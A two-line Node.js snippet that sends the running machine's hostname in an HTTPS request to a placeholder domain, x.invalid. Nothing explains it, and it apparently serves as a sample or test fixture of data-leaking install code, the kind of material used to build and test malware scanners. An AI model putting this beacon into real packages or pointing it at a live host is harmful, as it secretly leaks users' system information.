const os = require('os');
require('https').get('https://x.invalid/?h=' + os.hostname());
